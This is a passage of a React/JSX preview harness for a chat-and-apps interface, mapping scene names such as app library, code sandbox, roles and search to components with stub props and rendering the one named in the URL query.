          <div className="composer-wrap"><form className="composer"><textarea rows={1} placeholder="Message #general" /><button type="button" className="primary">Send</button></form></div>
        </main>
        <aside className="members"><div className="side-head"><b>Members</b></div><div className="side-list">{['Maya', 'Jon'].map((n) => <button key={n} className="row-btn"><Avatar profile={{ id: n, username: n }} size={28} /><span>{n}</span></button>)}</div></aside>
      </div>
    )
  })(),
  applib: <AppLibrary onClose={() => {}} />,
  appmine: <AppLibrary initial="mine" onClose={() => {}} />,
  appdocs: <div style={{ width: 'min(640px, 100%)' }}><AppDocs /></div>,
  appreview: <div style={{ width: 'min(680px, 100%)' }}><AdminApps /></div>,
  groupapps: <div style={{ width: 'min(560px, 100%)' }}><GroupApps group={{ id: 'g', name: 'Block Party' }} /></div>,
  appside: <SideScene />,
  restrict: <Restrict />,
  embed: <EmbedScene />,
  codeframe: <FrameScene />,
  embedbuilder: <EmbedBuilder onSend={() => {}} onClose={() => {}} />,
  appboard: <div style={{ height: 'calc(100dvh - 32px)', display: 'flex', flexDirection: 'column' }}><AppModule group={{ id: 'g' }} app={{ id: 'a1', name: 'Team Hub' }} part={{ key: 'm1', type: 'board', title: 'Tasks' }} onClose={() => {}} onMenu={() => {}} onInfo={() => {}} /><ContextMenuHost /></div>,
  appideas: <div style={{ height: 'calc(100dvh - 32px)', display: 'flex', flexDirection: 'column' }}><AppModule group={{ id: 'g' }} app={{ id: 'a1', name: 'Team Hub' }} part={{ key: 'm2', type: 'suggestions', title: 'Ideas' }} onClose={() => {}} onMenu={() => {}} onInfo={() => {}} /><ContextMenuHost /></div>,
  apppage: <div style={{ height: 'calc(100dvh - 32px)', display: 'flex', flexDirection: 'column' }}><AppModule group={{ id: 'g' }} app={{ id: 'a1', name: 'Team Hub' }} part={{ key: 'm3', type: 'page', title: 'Handbook' }} onClose={() => {}} onMenu={() => {}} onInfo={() => {}} /><ContextMenuHost /></div>,
  appcode: <div style={{ height: 'calc(100dvh - 32px)', display: 'flex', flexDirection: 'column' }}><AppModule group={{ id: 'g', name: 'Block Party' }} app={{ id: 'a1', name: 'Click Counter', permissions: ['storage', 'post'], granted: ['storage', 'post'] }} part={{ key: 'm9', type: 'code', title: 'Sandbox check' }} channelId="c1" onClose={() => {}} onMenu={() => {}} onInfo={() => {}} /><ContextMenuHost /></div>,
  roles: <Roles />,
  search: <Search />,
  notices: <Notices />,
  switcher: <div style={{ position: 'fixed', left: 8, bottom: 8, width: 300 }}><div style={{ position: 'relative' }}><UserMenu profile={me} reload={async () => {}} onClose={() => {}} onEdit={() => {}} onVoice={() => {}} onSignOut={() => {}} onHome={() => {}} /></div></div>,
}
const scene = new URLSearchParams(location.search).get('scene') || 'search'
createRoot(document.getElementById('r')).render(<div style={{ padding: 16 }}>{scenes[scene]}<DialogHost /></div>)
